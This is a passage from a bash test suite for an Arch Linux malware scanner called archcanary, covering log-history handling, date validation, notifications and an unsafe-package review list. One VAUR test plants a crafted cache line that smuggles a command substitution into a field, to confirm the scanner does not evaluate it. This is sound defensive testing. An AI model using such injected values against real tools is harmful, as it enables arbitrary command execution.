    if [[ $rc -eq 1 && "$out" == *"Error: --start-date must be YYYY-MM-DD"*"not-a-date"* ]]; then
        pass "date_window_validation: malformed --start-date rejected with exit 1"
    else
        fail "date_window_validation: expected rejection of malformed --start-date, rc=$rc, out: $out"
    fi

    rc=0
    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --end-date=garbage-end 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"Error: --end-date must be YYYY-MM-DD"*"garbage-end"* ]]; then
        pass "date_window_validation: malformed --end-date rejected with exit 1"
    else
        fail "date_window_validation: expected rejection of malformed --end-date, rc=$rc, out: $out"
    fi

    # Unpadded values sort wrong as a plain string vs. a real ISO date.
    rc=0
    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --start-date=2026-9-1 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"Error: --start-date must be YYYY-MM-DD"* ]]; then
        pass "date_window_validation: unpadded --start-date rejected, not silently misparsed"
    else
        fail "date_window_validation: expected rejection of unpadded --start-date, rc=$rc, out: $out"
    fi

    rc=0
    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --start-date=2026-06-01 --end-date=2026-06-10 2>&1) || rc=$?
    if [[ "$out" != *"Error: --start-date"* && "$out" != *"Error: --end-date"* ]]; then
        pass "date_window_validation: well-formed window accepted"
    else
        fail "date_window_validation: well-formed window wrongly rejected, rc=$rc, out: $out"
    fi
}

# ---------------------------------------------------------------------------
# check_logs — LOG_HIST "seen once" downgrade. A historical (no-longer-
# installed) match only counts as a warning the first time; a repeat scan of
# the exact same install event prints LOG_HIST_SEEN instead and stays
# exit-code-neutral, while a genuinely new install of the same package name
# is still flagged fresh.
# ---------------------------------------------------------------------------
test_check_logs_seen_once() {
    local tmpdir log_file pkglist cache_home out rc

    tmpdir=$(mktemp -d)
    log_file="$tmpdir/pacman.log"
    pkglist="$tmpdir/package_list.txt"
    cache_home="$tmpdir/xdg-cache"
    printf 'zzz-test-seen-pkg\n' > "$pkglist"

    cat > "$log_file" <<'EOF'
[2026-07-01T10:00:00-0600] [ALPM] installed zzz-test-seen-pkg (1.0-1)
EOF

    local base_args=(
        --package-list="$pkglist"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --chaos-rat-list="$tmpdir/chaos_rat_empty.txt"
        --no-notify
    )

    # First run: fresh finding -> LOG_HIST, exit code reflects a warning.
    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports_empty.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"LOG_HIST: zzz-test-seen-pkg"* && $rc -ge 1 ]]; then
        pass "check_logs: first-time historical match tagged LOG_HIST and flagged"
    else
        fail "check_logs: expected first-run LOG_HIST + nonzero exit, out: $out rc=$rc"
    fi
    if [[ -s "$cache_home/archcanary/log_hist_seen.txt" ]]; then
        pass "check_logs: first run recorded the match in log_hist_seen.txt"
    else
        fail "check_logs: log_hist_seen.txt missing/empty after first run"
    fi

    # Second run, same log + same seen-file: downgraded to LOG_HIST_SEEN,
    # exit-code-neutral like LOG_OLD.
    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports_empty.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"LOG_HIST_SEEN: zzz-test-seen-pkg"* && "$out" != *"LOG_HIST: zzz-test-seen-pkg"* ]]; then
        pass "check_logs: repeat scan of the same event downgraded to LOG_HIST_SEEN"
    else
        fail "check_logs: expected LOG_HIST_SEEN on repeat scan, out: $out"
    fi
    if [[ $rc -eq 0 ]]; then
        pass "check_logs: LOG_HIST_SEEN-only scan is exit-code-neutral (exit 0)"
    else
        fail "check_logs: LOG_HIST_SEEN-only scan should exit 0, got rc=$rc"
    fi

    # A genuinely new install (different timestamp) of the same package name
    # is a distinct event -> fresh LOG_HIST, not silenced by the earlier one.
    cat > "$log_file" <<'EOF'
[2026-07-01T10:00:00-0600] [ALPM] installed zzz-test-seen-pkg (1.0-1)
[2026-08-01T10:00:00-0600] [ALPM] installed zzz-test-seen-pkg (2.0-1)
EOF
    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports_empty.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"LOG_HIST: zzz-test-seen-pkg (installed on 2026-08-01"* && \
          "$out" == *"LOG_HIST_SEEN: zzz-test-seen-pkg (installed on 2026-07-01"* ]]; then
        pass "check_logs: a new install event for the same name is flagged fresh"
    else
        fail "check_logs: new install event wrongly silenced by earlier seen entry, out: $out"
    fi

    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# check_logs — LOG_MIGRATED. A package that graduated from the AUR into a
# repo (official or third-party) is still installed, just no longer foreign
# per pacman -Qmq -- a log hit for it must not be reported as "removed" the
# way a genuinely-uninstalled LOG_HIST match is, but it also must NOT be
# downgraded to zero severity, since "no longer foreign" is not the same as
# "verified safe" (e.g. a third-party repo, or a name collision). Uses a
# real, always-installed repo package (pacman itself) instead of a
# zzz-test-* fixture, since this path depends on the real `pacman -Qq`
# lookup and there is no override mechanism for it (see test_check_logs'
# header comment for the same limitation on the LOG_HIT path).
# ---------------------------------------------------------------------------
test_check_logs_migrated() {
    local tmpdir log_file pkglist cache_home out rc

    tmpdir=$(mktemp -d)
    log_file="$tmpdir/pacman.log"
    pkglist="$tmpdir/package_list.txt"
    cache_home="$tmpdir/xdg-cache"
    printf 'pacman\n' > "$pkglist"

    # Date is after the base list's campaign_cutoff (2026-06-09) -- LOG_OLD
    # takes priority over LOG_MIGRATED (like it does over LOG_HIT/LOG_HIST),
    # so a pre-cutoff date here would mask the branch this test targets.
    cat > "$log_file" <<'EOF'
[2026-07-01T10:00:00-0600] [ALPM] installed pacman (1.0-1)
EOF

    local base_args=(
        --package-list="$pkglist"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --chaos-rat-list="$tmpdir/chaos_rat_empty.txt"
        --no-notify
    )

    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports_empty.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?

    if [[ "$out" == *"LOG_MIGRATED: pacman"* && "$out" != *"LOG_HIST: pacman"* ]]; then
        pass "check_logs: still-installed, no-longer-foreign match tagged LOG_MIGRATED, not LOG_HIST"
    else
        fail "check_logs: expected LOG_MIGRATED for pacman (real, non-foreign, installed), out: $out"
    fi
    if [[ $rc -eq 1 ]]; then
        pass "check_logs: LOG_MIGRATED keeps LOG_HIST's severity (exit 1), not silenced to 0"
    else
        fail "check_logs: LOG_MIGRATED should exit 1 like LOG_HIST, got rc=$rc"
    fi

    # Repeat scan: LOG_MIGRATED is a current-install fact, not a one-time
    # historical event -- unlike LOG_HIST it must NOT be downgraded to a
    # "_SEEN" variant (and must not collide with LOG_HIST's seen_map at all).
    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports_empty.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"LOG_MIGRATED: pacman"* && "$out" != *"LOG_MIGRATED_SEEN"* && $rc -eq 1 ]]; then
        pass "check_logs: LOG_MIGRATED repeats every scan (not deduped like LOG_HIST)"
    else
        fail "check_logs: expected LOG_MIGRATED again on repeat scan, out: $out rc=$rc"
    fi

    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# Run all tests
# ---------------------------------------------------------------------------
echo "=== Matching Tests ==="

test_notify_history() {
    local t out
    if [[ $EUID -eq 0 ]]; then
        pass "notify_history: skipped as root (history needs a user)"
        return
    fi
    t=$(mktemp -d)
    mkdir "$t/st" "$t/bin"
    printf ' WARNING: suspicious autostart entry: /x/a.desktop\n RESULT: REVIEW NEEDED - x\n' >"$t/st/last-scan.log"
    printf '#!/bin/sh\n:\n' >"$t/bin/notify-send"; chmod +x "$t/bin/notify-send"
    local env=(env HOME="$t" PATH="$t/bin:$PATH" ARCHCANARY_NOTIFY_LOG="$t/n.tsv" ARCHCANARY_STATE_DIR="$t/st")
    "${env[@]}" bash "$REPO_DIR/archcanary.sh" --notify-check
    "${env[@]}" bash "$REPO_DIR/archcanary.sh" --notify-check
    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --last)
    if [[ "$(wc -l <"$t/n.tsv")" -eq 1 && "$out" == *"WARNING: suspicious autostart entry: /x/a.desktop"* ]]; then
        pass "notify_history: one entry per scan result, --last shows the finding"
    else
        fail "notify_history: unexpected history: $(cat "$t/n.tsv")"
    fi
    printf '2026-01-01T00:00:00\tt\tsee scan log\tscan\n' >"$t/n.tsv"
    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --last)
    if [[ "$out" == *"source: scan"* ]]; then
        pass "notify_history: --last keeps detail and source apart"
    else
        fail "notify_history: --last mixed up fields: $out"
    fi
    mkdir "$t/st2"
    printf '  WARNING: 1 possibly infected package(s):\n  - pinpkg (installed: x)\n RESULT: INFECTED - x\n' >"$t/st2/last-scan.log"
    "${env[@]}" ARCHCANARY_STATE_DIR="$t/st2" bash "$REPO_DIR/archcanary.sh" --notify-check
    if tail -1 "$t/n.tsv" | grep -q 'infected package(s): - pinpkg'; then
        pass "notify_history: a finding that ends in ':' includes the next line"
    else
        fail "notify_history: package name missing from detail: $(tail -1 "$t/n.tsv")"
    fi
    "${env[@]}" bash "$REPO_DIR/archcanary.sh" --last-clear >/dev/null
    if [[ ! -s "$t/n.tsv" ]]; then
        pass "notify_history: --last-clear empties the list"
    else
        fail "notify_history: --last-clear left entries"
    fi
    rm -rf "$t"
}

# ---------------------------------------------------------------------------
# test_systemd_unit_percent_escape — systemd expands a lone % in Exec*= lines
# as a unit specifier before sh runs; literal percents must be written %%.
# ---------------------------------------------------------------------------
test_systemd_unit_percent_escape() {
    local hits
    hits=$(grep -nE '^Exec[A-Za-z]*=' "$REPO_DIR"/systemd/system/*.service \
        | sed 's/%%//g' | grep '%' || true)
    if [[ -z "$hits" ]]; then
        pass "systemd_unit_percent_escape: no unescaped % in system unit Exec lines"
    else
        fail "systemd_unit_percent_escape: unescaped % in Exec line: $hits"
    fi
}

$VERBOSE && msg ""

$VERBOSE && msg "--- Test 1: suffix_ambiguity ---"
test_suffix_ambiguity

$VERBOSE && msg "--- Test 2: substring ---"
test_substring

$VERBOSE && msg "--- Test 3: empty_list ---"
test_empty_list

$VERBOSE && msg "--- Test 4: comments_parsing ---"
test_comments_parsing

$VERBOSE && msg "--- Test 5: specials ---"
test_specials

$VERBOSE && msg "--- Test 6: cli_flag (--package-list) ---"
test_cli_flag

$VERBOSE && msg "--- Test 7: npm_cli_flag (--malicious-npm-list) ---"
test_npm_cli_flag
test_search_packages_audit_link

$VERBOSE && msg "--- Test 8: actual_list_integrity ---"
test_actual_list_integrity

$VERBOSE && msg "--- Test 9: check_ldso ---"
test_check_ldso

$VERBOSE && msg "--- Test 10: check_systemd hardened ---"
test_check_systemd_hardened

$VERBOSE && msg "--- Test 11: check_autostart ---"
test_check_autostart

$VERBOSE && msg "--- Test 12: pkgbuild_obfuscation ---"
test_pkgbuild_obfuscation
test_pkgbuild_for
test_alpm_hook
test_yay_lua_tonumber_match
test_yay_hook_gopher_lua

$VERBOSE && msg "--- Test 13: check_kmod ---"
test_check_kmod

$VERBOSE && msg "--- Test check_pkginteg: ELF vs non-binary classification ---"
test_check_pkginteg

$VERBOSE && msg "--- Test 14: check_bpftool allowlist ---"
test_check_bpftool_allowlist

$VERBOSE && msg "--- Test 15: bundled_list_path /usr/bin layout ---"
test_bundled_list_path_usr_bin_layout

$VERBOSE && msg "--- Test 16: allowlist_cli value validation ---"
test_allowlist_cli

$VERBOSE && msg "--- Test 17: RESULT banner skip-only wording ---"
test_result_banner_skip_only_wording

$VERBOSE && msg "--- Test 18: doctor stale bash completion detection ---"
test_doctor_stale_completion

$VERBOSE && msg "--- Test 19: doctor stale yay init.lua detection ---"
test_doctor_stale_yay_init

$VERBOSE && msg "--- Test 19b: yay hook printf hex/octal Lua port ---"
test_yay_hook_printf_hex

$VERBOSE && msg "--- Test 19c: yay hook Pattern 14/15 Lua ports ---"
test_yay_hook_priv_esc_mutable

$VERBOSE && msg "--- Test 19d: yay hook pipe-to-shell anchor ---"
test_yay_hook_pipe_anchor

$VERBOSE && msg "--- Test 19e: yay hook has no %f frontier pattern ---"
test_yay_hook_no_frontier

$VERBOSE && msg "--- Test 19f: yay hook Pattern 16 (deceptive Unicode) Lua port ---"
test_yay_hook_deceptive_unicode

$VERBOSE && msg "--- Test 19g: yay hook Pattern 17 (.install backdoor account) Lua port ---"
test_yay_hook_backdoor_account

$VERBOSE && msg "--- Test 20: check_logs pre-campaign date correlation ---"
test_check_logs

$VERBOSE && msg "--- Test 21: doctor stale paru PreBuildCommand hook detection ---"
test_doctor_stale_paru_hook

$VERBOSE && msg "--- Test 22: install.sh paru.conf seed/uninstall logic ---"
test_install_paru_conf

$VERBOSE && msg "--- Test 23: --color flag validation ---"
test_color_flag_validation

$VERBOSE && msg "--- Test 24: enumerate_local_users filtering ---"
test_enumerate_local_users

$VERBOSE && msg "--- Test 25: scan-all-homes worst-of-N aggregation ---"
test_scan_all_homes_worst_of_n

$VERBOSE && msg "--- Test 26: scan-all-homes root guard ---"
test_scan_all_homes_root_guard

$VERBOSE && msg "--- Test 27: scan-all-homes flag wiring (--full exclusion) ---"
test_scan_all_homes_flag_wiring

$VERBOSE && msg "--- Test 28: _refresh_aur_audit RED versions companion file ---"
test_refresh_aur_audit_versions

$VERBOSE && msg "--- Test 29: _refresh_aur_audit clears stale versions data on empty capture ---"
test_refresh_aur_audit_versions_stale_clear

$VERBOSE && msg "--- Test 30: check_logs LOG_HIST seen-once downgrade ---"
test_check_logs_seen_once

$VERBOSE && msg "--- Test 31: scan-all-homes doesn't leak invoking user's list paths to other users ---"
test_scan_all_homes_no_cross_user_list_paths

$VERBOSE && msg "--- Test 32: root-install bundled lists are world-readable regardless of umask ---"
test_root_install_bundled_lists_world_readable

$VERBOSE && msg "--- Test 33: resolve_scan_user_opts (--scan-user resolution) ---"
test_resolve_scan_user_opts

$VERBOSE && msg "--- check_current install-date cutoff ---"
test_check_current_install_date_cutoff

$VERBOSE && msg "--- package allowlist pin ---"
test_package_allowlist_pin

$VERBOSE && msg "--- Test 34: --scan-user CLI flags (root guard, doctor, mutual exclusion) ---"
test_scan_user_cli_flags

$VERBOSE && msg "--- Test 35: --scan-user targets only the named users ---"
test_scan_user_targets_named_users_only

$VERBOSE && msg "--- Test 36: --scan-user per-user check-table rendering ---"
test_scan_user_per_user_checks

$VERBOSE && msg "--- Test 37: per-user summary scoped to --scan-user only ---"
test_scan_user_summary_scope

$VERBOSE && msg "--- Test 38: general checks still shown alongside --scan-user ---"
test_scan_user_general_check_still_shown

$VERBOSE && msg "--- Test 39: --scan-user flag-interaction NOTEs ---"
test_warn_scan_homes_flag_interactions

$VERBOSE && msg "--- Test 40: resolve_and_store_scan_users (early --scan-user validation) ---"
test_resolve_and_store_scan_users

$VERBOSE && msg "--- Test 41: --scan-user section header lists deduped names ---"
test_sah_section_header_deduped_names

$VERBOSE && msg "--- Test 42: package allowlist (checks [1]/[2]) ---"
test_package_allowlist

$VERBOSE && msg "--- Test 43: check_pkgbuild_caches date window (mtime filter) ---"
test_pkgbuild_cache_mtime_window

$VERBOSE && msg "--- Test 44: --start-date/--end-date format validation ---"
test_date_window_validation

$VERBOSE && msg "--- Test 45: check_logs LOG_MIGRATED (still installed, no longer foreign) ---"
test_check_logs_migrated

$VERBOSE && msg "--- Test 46: systemd unit Exec lines escape % ---"
test_systemd_unit_percent_escape

$VERBOSE && msg "--- Test 47: notification history (--last, --last-clear, --notify-check) ---"
test_notify_history

test_vaur() {
    local t out rc=0
    t=$(mktemp -d)
    mkdir "$t/bin"
    cat > "$t/bin/curl" << 'FAKECURL'
#!/bin/sh
case "$*" in
    *vaur.butterfly.so*page=1*)
        printf '%s' '{"rows":[{"Findings":["a \"Name\":\"evil\" },{ quote"],"Name":"zzz-vaur-low","Score":4,"Version":"1.0-1","Status":"unsafe"}],"total":2,"page":1,"pages":2}' ;;
    *vaur.butterfly.so*page=2*)
        [ -n "$VAUR_FAIL" ] && exit 22
        printf '%s' '{"rows":[{"Findings":[],"Name":"zzz-vaur-other","Score":9,"Version":"2:3.0-1","Status":"unsafe"}],"total":2,"page":2,"pages":2}' ;;
    *) echo zzz-vaur-dummy ;;
esac
FAKECURL
    cat > "$t/bin/pacman" << 'FAKEPAC'
#!/bin/sh
[ "$1" = "-Qm" ] && echo "zzz-vaur-low 0.9-1"
exit 0
FAKEPAC
    chmod +x "$t/bin/curl" "$t/bin/pacman"
    local env=(env HOME="$t" XDG_CONFIG_HOME="$t/.config" XDG_CACHE_HOME="$t/.cache" PATH="$t/bin:$PATH"
               PACKAGE_ALLOWLIST_FILE="$t/none" PACMAN_LOG_GLOB="$t/none" VAUR_LIST=)

    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --vaur --no-notify --color=never 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"zzz-vaur-low [Low, score 4/10] installed 0.9-1, reviewed 1.0-1 (other version)"* && "$out" == *"--allowlist-add=package:NAME"* && "$out" != *zzz-vaur-other* ]]; then
        pass "vaur: installed unsafe package warns with exit 1"
    else
        fail "vaur: rc=$rc output: $out"
    fi

    out=$("${env[@]}" VAUR_FAIL=1 bash "$REPO_DIR/archcanary.sh" --vaur --refresh --no-aur-audit --no-notify --color=never 2>&1) || true
    if [[ "$out" == *"failed to fetch the VAUR list"* && "$(wc -l <"$t/.config/archcanary/vaur_unsafe.txt")" -eq 2 ]]; then
        pass "vaur: a partial download keeps the cached list"
    else
        fail "vaur: cache clobbered: $out"
    fi

    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --full --no-notify --color=never 2>&1) || true
    if [[ "$out" == *"[14] VAUR unsafe reviews"* ]]; then
        pass "vaur: included in --full"
    else
        fail "vaur: missing from --full: $out"
    fi

    out=$("${env[@]}" VAUR_LIST="$t/absent" VAUR_FAIL=1 bash "$REPO_DIR/archcanary.sh" --full --no-aur-audit --no-notify --color=never 2>&1) || true
    if [[ "$out" == *"VAUR unsafe reviews"*"skipped (no list)"* ]]; then
        pass "vaur: a failed download under --full is a skip"
    else
        fail "vaur: failed download under --full: $out"
    fi

    local list="$t/.config/archcanary/vaur_unsafe.txt"
    echo 'zzz-vaur-low 4 0.9-1' >"$list"
    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --vaur --no-notify --color=never 2>&1) || true
    if [[ "$out" == *"installed 0.9-1, reviewed 0.9-1 (same version)"* ]]; then
        pass "vaur: a matching version is marked"
    else
        fail "vaur: same version: $out"
    fi
    printf '#!/bin/sh\n[ "$1" = "-Qm" ] && echo "zzz-vaur-git r2.def-1"\nexit 0\n' >"$t/bin/pacman"
    echo 'zzz-vaur-git 4 r1.abc-1' >"$list"
    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --vaur --no-notify --color=never 2>&1) || true
    if [[ "$out" == *"reviewed r1.abc-1 (VCS package, versions not comparable)"* ]]; then
        pass "vaur: a VCS package is not called another version"
    else
        fail "vaur: VCS note: $out"
    fi
    printf 'zzz-vaur-low EUID[$(touch %s)] 1\n' "$t/pwned" >"$list"
    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --vaur --no-notify --color=never 2>&1) || true
    if [[ ! -e "$t/pwned" && "$out" == *"RESULT: CLEAN"* ]]; then
        pass "vaur: a crafted cache line is skipped, not evaluated"
    else
        fail "vaur: crafted cache line: $out"
    fi

    echo keep >"$t/target"
    ln -sf "$t/target" "$list"
    out=$("${env[@]}" bash "$REPO_DIR/archcanary.sh" --vaur --refresh --no-aur-audit --no-notify --color=never 2>&1) || true
    if [[ "$(cat "$t/target")" == keep && ! -L "$list" ]]; then
        pass "vaur: refresh replaces a symlinked cache instead of writing through it"
    else
        fail "vaur: symlinked cache written through: $out"
    fi
    rm -rf "$t"
}

$VERBOSE && msg "--- Test: VAUR unsafe reviews ---"
test_vaur

echo "=== Results: $PASS_COUNT PASS, $FAIL_COUNT FAIL ==="
[[ $FAIL_COUNT -eq 0 ]] || exit 1
